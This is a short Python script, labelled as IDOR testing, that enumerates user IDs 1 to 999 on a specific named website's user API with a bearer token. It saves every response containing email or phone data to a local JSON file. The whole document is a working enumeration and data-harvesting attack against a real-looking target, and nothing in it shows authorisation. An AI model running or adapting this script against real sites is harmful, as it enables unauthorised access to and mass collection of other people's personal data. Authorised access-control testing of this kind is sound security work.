# Python script for IDOR testing
import requests
import json
base_url = "https://mebkenya.com/api/user/"
headers = {"Authorization": "Bearer YOUR_TOKEN"}
valid_responses = []

for user_id in range(1, 1000):
    url = base_url + str(user_id)
    response = requests.get(url, headers=headers)
    
    if response.status_code == 200:
        # Check if response contains sensitive data
        if "email" in response.text or "phone" in response.text:
            valid_responses.append({
                "id": user_id,
                "status": response.status_code,
                "length": len(response.text),
                "data": response.json()
            })
            print(f"[+] Found: User ID {user_id}")

# Save results
with open("idor_results.json", "w") as f:
    json.dump(valid_responses, f, indent=2)
